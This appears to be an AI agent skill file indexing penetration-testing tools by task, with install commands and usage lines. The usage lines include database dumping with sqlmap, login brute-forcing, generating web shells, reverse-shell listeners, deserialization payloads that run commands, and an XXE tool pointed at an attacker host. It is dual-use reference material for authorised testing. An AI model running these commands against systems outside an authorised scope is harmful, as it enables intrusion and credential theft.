---
name: tools-reference
description: >
  Comprehensive index of penetration testing tools organized by use case.
  Maps each tool to its primary function, installation command, and the
  skills that use it. Use when selecting the right tool for a testing task
  or when a skill references a tool you need to install.
---

# Penetration Testing Tools Reference

## Purpose

Quick-reference index of security tools available on Kali Linux. Load this
alongside domain-specific skills to identify the right tool for each task.
Each entry includes: what it does, install command, and basic usage.

## Reconnaissance Tools

### Subdomain & Asset Discovery

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **subfinder** | Passive subdomain enumeration from multiple sources | `go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest` | `subfinder -d target.com -o subs.txt` |
| **amass** | Comprehensive subdomain enum (passive + active) | `apt install amass` | `amass enum -passive -d target.com -o amass.txt` |
| **assetfinder** | Fast subdomain discovery | `go install github.com/tomnomnom/assetfinder@latest` | `assetfinder --subs-only target.com` |
| **findomain** | Fast subdomain enum with monitoring | `apt install findomain` | `findomain -t target.com -o` |
| **puredns** | DNS brute-forcing with massdns | `go install github.com/d3mondev/puredns/v2@latest` | `puredns bruteforce wordlist.txt target.com` |
| **knockpy** | Subdomain enumeration and takeover check | `pip3 install knockpy` | `knockpy target.com` |
| **subjack** | Subdomain takeover detection | `go install github.com/haccer/subjack@latest` | `subjack -w subs.txt -c fingerprints.json` |
| **subzy** | Subdomain takeover via fingerprint matching | `go install github.com/PentestPad/subzy@latest` | `subzy run --targets subs.txt` |
| **bbot** | Recursive internet scanner (recon automation) | `pip3 install bbot` | `bbot -t target.com -f subdomain-enum` |
| **github-subdomains** | Find subdomains via GitHub code search | `go install github.com/gwen001/github-subdomains@latest` | `github-subdomains -d target.com -t TOKEN` |
| **csprecon** | Discover domains from Content-Security-Policy headers | `go install github.com/edoardottt/csprecon/cmd/csprecon@latest` | `echo target.com \| csprecon` |

### DNS Resolution & Permutation

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **massdns** | High-performance bulk DNS resolver | `apt install massdns` | `massdns -r resolvers.txt -t A -o S subs.txt > resolved.txt` |
| **shuffledns** | massdns wrapper with wildcard filtering | `go install github.com/projectdiscovery/shuffledns/cmd/shuffledns@latest` | `shuffledns -d target.com -w wordlist.txt -r resolvers.txt` |
| **dnsx** | Multi-purpose DNS toolkit (resolve, filter, probe) | `go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest` | `cat subs.txt \| dnsx -silent -a -resp` |
| **altdns** | Subdomain permutation and resolution | `pip3 install py-altdns` | `altdns -i subs.txt -o permutations.txt -w words.txt -r -s resolved.txt` |
| **dnsgen** | DNS name permutation generator | `pip3 install dnsgen` | `cat subs.txt \| dnsgen - \| massdns -r resolvers.txt -o S` |
| **alterx** | Fast customizable subdomain wordlist generator | `go install github.com/projectdiscovery/alterx/cmd/alterx@latest` | `cat subs.txt \| alterx -o permutations.txt` |
| **gotator** | DNS wordlist generator via permutations | `go install github.com/Josue87/gotator@latest` | `gotator -sub subs.txt -perm permutations.txt -depth 1` |
| **hakrevdns** | Fast reverse DNS lookup | `go install github.com/hakluke/hakrevdns@latest` | `cat ips.txt \| hakrevdns -d` |

### Port Scanning

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **naabu** | Fast port scanner (ProjectDiscovery) | `go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest` | `naabu -host target.com -top-ports 1000 -o ports.txt` |
| **nmap** | Comprehensive port/service scanner | `apt install nmap` | `nmap -sC -sV -oA scan target.com` |
| **masscan** | High-speed TCP port scanner | `apt install masscan` | `masscan -p1-65535 target.com --rate=1000` |
| **rustscan** | Fast port scanner feeding nmap | `apt install rustscan` | `rustscan -a target.com -- -sC -sV` |

### HTTP Probing & Fingerprinting

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **httpx** | HTTP probing, tech detection, status codes | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` | `cat subs.txt \| httpx -title -tech-detect -status-code` |
| **whatweb** | Web technology fingerprinting | `apt install whatweb` | `whatweb -a 3 https://target.com` |
| **wafw00f** | WAF detection and fingerprinting | `apt install wafw00f` | `wafw00f https://target.com` |
| **wappalyzer** | Browser-based tech detection | Browser extension | Manual inspection |
| **graphw00f** | GraphQL server engine fingerprinting | `pip3 install graphw00f` | `graphw00f -d -t https://target.com/graphql` |
| **cdncheck** | Identify CDN/WAF technology for IPs | `go install github.com/projectdiscovery/cdncheck/cmd/cdncheck@latest` | `echo target.com \| cdncheck` |

### Content & Directory Discovery

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **ffuf** | Fast web fuzzer (directories, params, vhosts) | `apt install ffuf` | `ffuf -u https://target.com/FUZZ -w wordlist.txt -mc 200,301,302,403` |
| **feroxbuster** | Recursive content discovery | `apt install feroxbuster` | `feroxbuster -u https://target.com -w wordlist.txt --depth 3` |
| **gobuster** | Directory/DNS/vhost brute-forcing | `apt install gobuster` | `gobuster dir -u https://target.com -w wordlist.txt` |
| **dirsearch** | Web path discovery | `apt install dirsearch` | `dirsearch -u https://target.com -e php,asp,aspx,jsp` |
| **dirb** | URL brute-forcer | `apt install dirb` | `dirb https://target.com /usr/share/dirb/wordlists/common.txt` |
| **kiterunner** | API endpoint brute-forcer (context-aware) | `go install github.com/assetnote/kiterunner/cmd/kr@latest` | `kr scan https://target.com -w routes-large.kite` |

### URL & Endpoint Collection

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **katana** | Web crawler for endpoint discovery | `go install github.com/projectdiscovery/katana/cmd/katana@latest` | `katana -u https://target.com -d 3 -o urls.txt` |
| **waybackurls** | Fetch URLs from Wayback Machine | `go install github.com/tomnomnom/waybackurls@latest` | `echo target.com \| waybackurls > wayback.txt` |
| **gau** | Fetch URLs from multiple archives | `go install github.com/lc/gau/v2/cmd/gau@latest` | `gau target.com --threads 5 > gau.txt` |
| **waymore** | Enhanced Wayback URL fetching (more sources) | `pip3 install waymore` | `waymore -i target.com -mode U -oU wayback_urls.txt` |
| **hakrawler** | JS-aware web crawler | `go install github.com/hakluke/hakrawler@latest` | `echo https://target.com \| hakrawler -d 3` |
| **gospider** | Web spidering with form submission | `go install github.com/jaeles-project/gospider@latest` | `gospider -s https://target.com -d 3 -o output` |

### JavaScript Analysis & Secret Extraction

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **LinkFinder** | Find endpoints in JavaScript files | `pip3 install LinkFinder` | `python3 linkfinder.py -i https://target.com/app.js -o cli` |
| **jsluice** | Extract URLs, paths, and secrets from JS | `go install github.com/BishopFox/jsluice/cmd/jsluice@latest` | `cat app.js \| jsluice urls` |
| **SecretFinder** | Find secrets and API keys in JS files | `git clone https://github.com/m4ll0k/SecretFinder` | `python3 SecretFinder.py -i https://target.com/app.js -o cli` |
| **jsleak** | Find secrets and links in JavaScript | `go install github.com/channyein1337/jsleak@latest` | `echo https://target.com \| jsleak -s` |
| **xnLinkFinder** | Discover endpoints and parameters | `pip3 install xnLinkFinder` | `xnLinkFinder -i https://target.com -o endpoints.txt` |

### Parameter & Input Discovery

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **arjun** | Hidden HTTP parameter discovery | `pip3 install arjun` | `arjun -u https://target.com/endpoint` |
| **paramspider** | URL parameter mining from archives | `pip3 install paramspider` | `paramspider -d target.com` |
| **x8** | Hidden parameter discovery (Rust) | `cargo install x8` | `x8 -u https://target.com/api -w params.txt` |
| **Param Miner** | Burp extension for hidden params | Burp BApp Store | Enable in Burp → auto-mines params |

### Screenshot & Visual Recon

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **gowitness** | Web screenshot tool | `go install github.com/sensepost/gowitness@latest` | `gowitness scan file -f urls.txt` |
| **aquatone** | Visual inspection of websites | GitHub releases | `cat urls.txt \| aquatone -out aquatone_report` |
| **eyewitness** | Web application screenshot | `apt install eyewitness` | `eyewitness -f urls.txt --web` |

### Pipeline Utilities

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **anew** | Append new unique lines to files | `go install github.com/tomnomnom/anew@latest` | `cat new_urls.txt \| anew all_urls.txt` |
| **gf** | Grep wrapper with pattern collections | `go install github.com/tomnomnom/gf@latest` | `cat urls.txt \| gf xss` |
| **uro** | Declutter URL lists for crawling/pentesting | `pip3 install uro` | `cat urls.txt \| uro > clean_urls.txt` |
| **unfurl** | Extract components from URLs | `go install github.com/tomnomnom/unfurl@latest` | `cat urls.txt \| unfurl --unique domains` |
| **qsreplace** | Replace query string parameter values | `go install github.com/tomnomnom/qsreplace@latest` | `cat urls.txt \| qsreplace FUZZ` |
| **interactsh** | OOB interaction server (blind SSRF/XSS) | `go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest` | `interactsh-client` |

### Secret & Credential Scanning

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **trufflehog** | Git repo secret scanning | `pip3 install trufflehog` | `trufflehog git https://github.com/org/repo` |
| **gitleaks** | Git secret detection | `apt install gitleaks` | `gitleaks detect -s /path/to/repo` |
| **git-dumper** | Dump exposed .git directories | `pip3 install git-dumper` | `git-dumper https://target.com/.git/ output/` |

### TLS/SSL Testing

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **testssl.sh** | TLS/SSL cipher and vulnerability testing | `apt install testssl.sh` | `testssl.sh https://target.com` |
| **sslyze** | SSL/TLS server config analysis | `pip3 install sslyze` | `sslyze target.com` |
| **sslscan** | SSL cipher enumeration | `apt install sslscan` | `sslscan target.com` |

---

## Vulnerability Assessment Tools

### Web Application Scanners

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **nuclei** | Template-based vulnerability scanner | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` | `nuclei -u https://target.com -t ~/nuclei-templates/` |
| **nikto** | Web server vulnerability scanner | `apt install nikto` | `nikto -h https://target.com` |
| **wapiti** | Web application vulnerability scanner | `apt install wapiti` | `wapiti -u https://target.com -o report` |
| **skipfish** | Active web app security scanner | `apt install skipfish` | `skipfish -o output https://target.com` |

### Proxy Tools (Intercepting & Testing)

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **Burp Suite** | Intercepting proxy, scanner, repeater | `apt install burpsuite` | Launch → Proxy → Intercept → configure browser |
| **OWASP ZAP** | Open-source intercepting proxy | `apt install zaproxy` | `zaproxy` → Quick Start → Automated Scan |
| **Caido** | Modern lightweight proxy | `curl -fsSL https://caido.io/install \| sh` | `caido` → configure browser proxy |
| **mitmproxy** | CLI intercepting proxy | `apt install mitmproxy` | `mitmproxy -p 8080` |

### SQL Injection

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **sqlmap** | Automated SQLi detection and exploitation | `apt install sqlmap` | `sqlmap -u "https://target.com/page?id=1" --batch --dbs` |
| **jSQL Injection** | GUI-based SQLi tool | `apt install jsql-injection` | Launch GUI → enter target URL |
| **ghauri** | Advanced SQLi detection | `pip3 install ghauri` | `ghauri -u "https://target.com/page?id=1"` |

### XSS Testing

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **dalfox** | Parameter analysis and XSS scanning | `go install github.com/hahwul/dalfox/v2@latest` | `dalfox url "https://target.com/page?q=test"` |
| **XSStrike** | Advanced XSS detection with fuzzing | `git clone https://github.com/s0md3v/XSStrike && pip3 install -r requirements.txt` | `python3 xsstrike.py -u "https://target.com/page?q=test"` |
| **kxss** | XSS reflection checker | `go install github.com/Emoe/kxss@latest` | `echo "https://target.com/page?q=test" \| kxss` |

### SSRF Testing

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **SSRFmap** | Automated SSRF detection and exploitation | `git clone https://github.com/swisskyrepo/SSRFmap` | `python3 ssrfmap.py -r request.txt -p url -m readfiles` |
| **Gopherus** | Generate gopher payloads for SSRF | `git clone https://github.com/tarunkant/Gopherus` | `python3 gopherus.py --exploit mysql` |
| **interactsh** | OOB interaction server for blind SSRF | `go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest` | `interactsh-client` |

### SSTI Testing

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **tplmap** | Server-Side Template Injection scanner | `git clone https://github.com/epinna/tplmap` | `python3 tplmap.py -u "https://target.com/page?name=test"` |
| **SSTImap** | Modern SSTI detection and exploitation | `git clone https://github.com/vladko312/SSTImap` | `python3 sstimap.py -u "https://target.com/page?name=test"` |

### Command Injection

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **commix** | Automated OS command injection | `apt install commix` | `commix -u "https://target.com/page?cmd=test"` |

### JWT Testing

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **jwt_tool** | JWT manipulation, cracking, and exploitation | `git clone https://github.com/ticarpi/jwt_tool && pip3 install -r requirements.txt` | `python3 jwt_tool.py <token> -M at` |
| **jwt-cracker** | JWT secret brute-forcing | `npm install -g jwt-cracker` | `jwt-cracker <token> <alphabet> <max-length>` |
| **hashcat** | JWT HMAC key cracking (mode 16500) | `apt install hashcat` | `hashcat -a 0 -m 16500 jwt.txt wordlist.txt` |

### Deserialization

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **ysoserial** | Java deserialization payload generator | Download from GitHub releases | `java -jar ysoserial.jar CommonsCollections1 'command'` |
| **phpggc** | PHP deserialization gadget chain generator | `git clone https://github.com/ambionics/phpggc` | `php phpggc Laravel/RCE1 system 'id'` |
| **pimpmykali** | Kali tool installer (includes ysoserial) | Script-based | Manual |

### NoSQL Injection

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **nosqlmap** | NoSQL injection scanner | `git clone https://github.com/codingo/NoSQLMap` | `python3 nosqlmap.py` |
| **nosqli** | NoSQL injection CLI tool | `go install github.com/Charlie-belmer/nosqli@latest` | `nosqli scan -t "https://target.com/api?id=1"` |

### CORS Misconfiguration

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **Corsy** | CORS misconfiguration scanner | `git clone https://github.com/s0md3v/Corsy` | `python3 corsy.py -u https://target.com` |
| **CORStest** | Simple CORS misconfiguration tester | `git clone https://github.com/RUB-NDS/CORStest` | `python3 corstest.py -u https://target.com` |

### CRLF Injection

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **crlfuzz** | Fast CRLF vulnerability scanner | `go install github.com/dwisiswant0/crlfuzz/cmd/crlfuzz@latest` | `crlfuzz -u "https://target.com"` |
| **CRLFsuite** | CRLF injection scanner suite | `pip3 install crlfsuite` | `crlfsuite -u "https://target.com"` |

### CSRF Testing

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **XSRFProbe** | CSRF audit and exploitation toolkit | `pip3 install xsrfprobe` | `xsrfprobe -u https://target.com` |

### Path Traversal

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **dotdotpwn** | Directory traversal fuzzer | `apt install dotdotpwn` | `dotdotpwn -m http -h target.com -x 8080 -f /etc/passwd` |

### Open Redirect

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **OpenRedireX** | Fuzzer for open redirect vulnerabilities | `git clone https://github.com/devanshbatham/OpenRedireX` | `python3 openredirex.py -l urls.txt -p payloads.txt` |
| **Oralyzer** | Open redirection analyzer | `git clone https://github.com/r0075h3ll/Oralyzer` | `python3 oralyzer.py -u "https://target.com/redirect?url=FUZZ"` |

### 403 Bypass

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **nomore403** | Bypass 403/401 restrictions with multiple techniques | `go install github.com/devploit/nomore403@latest` | `nomore403 -u https://target.com/admin` |

### Subdomain Takeover

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **subzy** | Subdomain takeover via fingerprint matching | `go install github.com/PentestPad/subzy@latest` | `subzy run --targets subs.txt` |
| **subjack** | Subdomain takeover detection | `go install github.com/haccer/subjack@latest` | `subjack -w subs.txt -c fingerprints.json` |

### Web Cache Poisoning

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **toxicache** | Web cache poisoning scanner | `go install github.com/xhzeem/toxicache@latest` | `toxicache -u https://target.com -w headers.txt` |

### GraphQL

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **GraphQLmap** | GraphQL pentesting scripting engine | `git clone https://github.com/swisskyrepo/GraphQLmap` | `python3 graphqlmap.py -u https://target.com/graphql` |
| **InQL** | Burp extension for GraphQL security testing | Burp BApp Store | Enable in Burp → introspection query analysis |
| **clairvoyance** | Obtain GraphQL schema without introspection | `pip3 install clairvoyance` | `clairvoyance https://target.com/graphql -o schema.json` |

### XXE Testing

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **xxeinjector** | Automated XXE injection | `git clone https://github.com/enjoiz/XXEinjector` | `ruby XXEinjector.rb --host=ATTACKER_IP --file=request.txt` |

### HTTP Smuggling

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **smuggler** | HTTP request smuggling scanner | `git clone https://github.com/defparam/smuggler` | `python3 smuggler.py -u https://target.com` |
| **h2csmuggler** | HTTP/2 cleartext smuggling | `git clone https://github.com/BishopFox/h2csmuggler` | `python3 h2csmuggler.py -x https://target.com` |

### Race Conditions

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **Turbo Intruder** | Burp extension for race conditions | Burp BApp Store | Burp → Extensions → Turbo Intruder |
| **racepwn** | Race condition testing | `go install github.com/racepwn/racepwn@latest` | `racepwn -len 100 -req request.txt` |

---

## Exploitation Tools

### Password & Credential Attacks

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **hashcat** | GPU-accelerated password cracking | `apt install hashcat` | `hashcat -a 0 -m 0 hashes.txt wordlist.txt` |
| **john** | CPU password cracking | `apt install john` | `john --wordlist=wordlist.txt hashes.txt` |
| **hydra** | Network login brute-forcer | `apt install hydra` | `hydra -l admin -P passwords.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"` |
| **medusa** | Parallel network login brute-forcer | `apt install medusa` | `medusa -h target.com -u admin -P passwords.txt -M http` |
| **patator** | Multi-purpose brute-forcer | `apt install patator` | `patator http_fuzz url=https://target.com/login method=POST body='user=FILE0&pass=FILE1' 0=users.txt 1=passwords.txt` |
| **CeWL** | Custom wordlist generator from website | `apt install cewl` | `cewl https://target.com -d 3 -w wordlist.txt` |

### Web Shell & Reverse Shell

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **weevely** | Stealth PHP web shell generator | `apt install weevely` | `weevely generate password shell.php` |
| **netcat/ncat** | Network connections / reverse shells | `apt install ncat` | Listener: `ncat -lvnp 4444` |
| **pwncat** | Python reverse shell handler | `pip3 install pwncat-cs` | `pwncat-cs -lp 4444` |
| **rlwrap** | Readline wrapper for shell stabilization | `apt install rlwrap` | `rlwrap ncat -lvnp 4444` |

### CMS Exploitation

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **wpscan** | WordPress vulnerability scanner | `apt install wpscan` | `wpscan --url https://target.com --enumerate ap,at,u` |
| **droopescan** | Drupal/Silverstripe/WordPress scanner | `pip3 install droopescan` | `droopescan scan drupal -u https://target.com` |
| **joomscan** | Joomla vulnerability scanner | `apt install joomscan` | `joomscan -u https://target.com` |
| **cmseek** | CMS detection and exploitation | `git clone https://github.com/Tuhinshubhra/CMSeeK` | `python3 cmseek.py -u https://target.com` |

---

## Source Code Review Tools

### Static Analysis (SAST)

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **semgrep** | Pattern-based static analysis | `pip3 install semgrep` | `semgrep scan --config auto /path/to/code` |
| **CodeQL** | Semantic code analysis | GitHub CodeQL CLI | `codeql database create db --language=javascript && codeql database analyze db` |
| **bandit** | Python security linter | `pip3 install bandit` | `bandit -r /path/to/python/code` |
| **brakeman** | Ruby on Rails security scanner | `gem install brakeman` | `brakeman -p /path/to/rails/app` |
| **spotbugs** | Java static analysis (with Find Security Bugs) | Maven/Gradle plugin | `mvn com.github.spotbugs:spotbugs-maven-plugin:check` |
| **eslint-plugin-security** | JavaScript security linting | `npm install eslint-plugin-security` | Add to .eslintrc → `eslint .` |
| **gosec** | Go security scanner | `go install github.com/securego/gosec/v2/cmd/gosec@latest` | `gosec ./...` |
| **phpstan** | PHP static analysis | `composer require phpstan/phpstan` | `phpstan analyse src/` |

### Dependency Scanning

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **trivy** | Container and dependency scanner | `apt install trivy` | `trivy fs --severity HIGH,CRITICAL .` |
| **grype** | Vulnerability scanner for containers/SBOM | `curl -sSfL https://raw.githubusercontent.com/anchore/grype/main/install.sh \| sh` | `grype dir:.` |
| **snyk** | Commercial dependency scanner (free tier) | `npm install -g snyk` | `snyk test` |
| **pip-audit** | Python dependency audit | `pip3 install pip-audit` | `pip-audit -r requirements.txt` |
| **npm audit** | Node.js dependency audit | Built into npm | `npm audit --production` |
| **retire.js** | JavaScript library vulnerability scanner | `npm install -g retire` | `retire --path /path/to/project` |
| **OWASP Dependency-Check** | Multi-language dependency scanner | Download from GitHub | `dependency-check.sh --project test --scan .` |

### Secret Detection in Code

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **semgrep** | Secret detection rules | `pip3 install semgrep` | `semgrep scan --config p/secrets /path/to/code` |
| **gitleaks** | Git history secret scanning | `apt install gitleaks` | `gitleaks detect -s /path/to/repo` |
| **trufflehog** | Deep commit history scanning | `pip3 install trufflehog` | `trufflehog filesystem /path/to/repo` |

---

## Network & Traffic Analysis Tools

| Tool | Purpose | Install | Basic Usage |
|------|---------|---------|-------------|
| **wireshark** | GUI packet analyzer | `apt install wireshark` | `wireshark` → Capture → select interface |
| **tcpdump** | CLI packet capture | `apt install tcpdump` | `tcpdump -i eth0 -w capture.pcap` |
| **mitmproxy** | Interactive TLS-capable intercepting proxy | `apt install mitmproxy` | `mitmproxy -p 8080` |
| **proxify** | Versatile HTTP/S proxy for traffic capture | `go install github.com/projectdiscovery/proxify/cmd/proxify@latest` | `proxify -addr :8888` |
| **metasploit** | Exploitation framework | `apt install metasploit-framework` | `msfconsole` → `search <exploit>` |

---

## Quick Reference — Tool by Vulnerability Type

| Vulnerability | Primary Tool | Alternative | Automated |
|---|---|---|---|
| SQL Injection | **sqlmap** | ghauri, jSQL | nuclei SQLi templates |
| XSS (Reflected/Stored) | **dalfox** | XSStrike, kxss | nuclei XSS templates |
| XSS (DOM) | **Burp Suite DOM Invader** | Manual browser DevTools | — |
| SSRF | **SSRFmap** | Gopherus (gopher payloads) | nuclei SSRF templates |
| SSTI | **tplmap** | SSTImap | nuclei SSTI templates |
| Command Injection | **commix** | Manual testing | nuclei cmd-injection templates |
| JWT Attacks | **jwt_tool** | hashcat (mode 16500) | nuclei JWT templates |
| Deserialization (Java) | **ysoserial** | — | nuclei deserialization templates |
| Deserialization (PHP) | **phpggc** | — | — |
| NoSQL Injection | **nosqlmap** | nosqli | nuclei NoSQL templates |
| XXE | **xxeinjector** | Manual DTD payloads | nuclei XXE templates |
| HTTP Smuggling | **smuggler** | h2csmuggler | — |
| Race Conditions | **Turbo Intruder** | racepwn | — |
| CORS Misconfiguration | **Corsy** | CORStest | nuclei CORS templates |
| CRLF Injection | **crlfuzz** | CRLFsuite | nuclei CRLF templates |
| CSRF | **XSRFProbe** | Burp CSRF PoC generator | — |
| Path Traversal | **dotdotpwn** | Manual testing | nuclei LFI templates |
| Open Redirect | **OpenRedireX** | Oralyzer | nuclei redirect templates |
| 403 Bypass | **nomore403** | Manual header testing | — |
| Web Cache Poisoning | **toxicache** | Manual header injection | nuclei cache templates |
| Subdomain Takeover | **subzy** | subjack | nuclei takeover templates |
| GraphQL | **GraphQLmap** | InQL, clairvoyance | nuclei GraphQL templates |
| Directory Discovery | **ffuf** | feroxbuster, gobuster, dirsearch | — |
| Subdomain Discovery | **subfinder** | amass, findomain, bbot | — |
| DNS Permutation | **altdns** | dnsgen, alterx, gotator | — |
| Port Scanning | **naabu** | nmap, masscan, rustscan | — |
| Parameter Discovery | **arjun** | paramspider, x8 | Param Miner (Burp) |
| JS Endpoint Extraction | **LinkFinder** | jsluice, xnLinkFinder | — |
| JS Secret Detection | **SecretFinder** | jsluice, jsleak | — |
| WordPress Vulns | **wpscan** | — | nuclei WordPress templates |
| Password Cracking | **hashcat** | john | — |
| Login Brute Force | **hydra** | medusa, patator | — |
| TLS/SSL Issues | **testssl.sh** | sslyze, sslscan | nuclei SSL templates |
| WAF Detection | **wafw00f** | — | — |
| Clickjacking | **Manual iframe PoC** | Burp Clickbandit | — |

## Constraints

- Tool availability depends on Kali Linux installation (`kali-tools-top10` covers most but not all)
- Go-based tools require Go 1.21+ to install from source
- Some tools need API keys for full functionality (Shodan, Censys, SecurityTrails)
- Always check tool version — older versions may lack features or have bugs
- Commercial tools (Burp Suite Pro, Snyk) have free tiers with limitations
- Rate-limit your automated tools to avoid disrupting target systems
